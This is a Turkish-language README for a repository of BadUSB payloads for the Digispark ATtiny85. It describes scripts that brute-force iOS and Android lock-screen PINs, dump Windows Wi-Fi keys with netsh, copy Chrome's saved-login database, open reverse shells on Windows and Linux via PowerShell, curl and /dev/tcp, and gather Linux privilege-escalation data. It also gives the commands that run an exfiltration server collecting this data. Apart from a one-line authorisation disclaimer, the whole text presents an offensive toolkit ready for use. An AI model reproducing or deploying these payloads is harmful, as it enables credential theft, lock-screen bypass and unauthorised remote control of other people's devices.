# Digispark ATtiny85 Payloads

Digispark ATtiny85 için payload reposudur. Her tek başına
derlenir hepsi "çıktıyı dosyaya yaz > base64 > dışarı gönder (exfill)"
mantığıyla çalışır.

> Yalnızca yetkili olduğunuz cihazlarda, lab veya yazılı izin verilmiş sistemlerde kullanın.

## Donanım / kurulum

- Digispark ATtiny85 (Default – 16.5 MHz), Micronucleus bootloader
- Arduino IDE > Tercihler > Ek Board URL: `http://digistump.com/package_digistump_index.json`
- Boards Manager > "Digistump AVR Boards"
- Kütüphane: `DigiKeyboard`
- iOS için adaptör gerekir

Payloadı Digispark ATtiny85 üzerine yüklemek için Arduino IDE üzerinde "Upload" butonuna basın ve ardından "Plug in your device" yazısı geldiğinde kartı takın.

## Scriptler

| Script | Hedef | Yöntem | Exfil |
|---|---|---|---|
| `ios_pin_bruteforce` | iOS kilit ekranı | PIN listesi + Apple kilit süreleri | Safari ile `GET /u/<id>?d=<b64>` |
| `android_pin_tester` | Android kilit ekranı | PIN listesi + bekleme | Log + `d=<b64>` |
| `win_revshell_exfil` | Windows 10/11 | Win+R > cmd > PowerShell | `POST /u/<id>` + TCP reverse shell |
| `win_wifi_dump` | Windows 10/11 | `netsh wlan show profiles key=clear` | `POST /u/<id>` |
| `win_chrome_creds` | Windows + Chrome | `Login Data` kopyası | `POST /u/<id>` |
| `linux_revshell_exfil` | Linux masaüstü | Ctrl+Alt+T > bash | `curl POST` + `/dev/tcp` shell |
| `linux_enum_report` | Linux | Keşif (SUID, cron, port, sudo) | `curl POST` |

## Exfil Sunucusu

```bash
python3 server/exfil_server.py --host 0.0.0.0 --port 8080 --shell-port 4444 --loot ./loot
```

- `POST /u/<id>` gövdesi base64 → çözülür, `loot/` altına yazılır, `loot/index.log`'a düşer
- `GET /u/<id>?d=<b64>` URL-safe base64 kabul eder
- Reverse shell: `nc` yerine pty köprüsü, `bash -i` etkileşimli çalışır

Çözümleme örneği:

```bash
base64 -d loot/wifi01_post_20260101-101500.bin
```
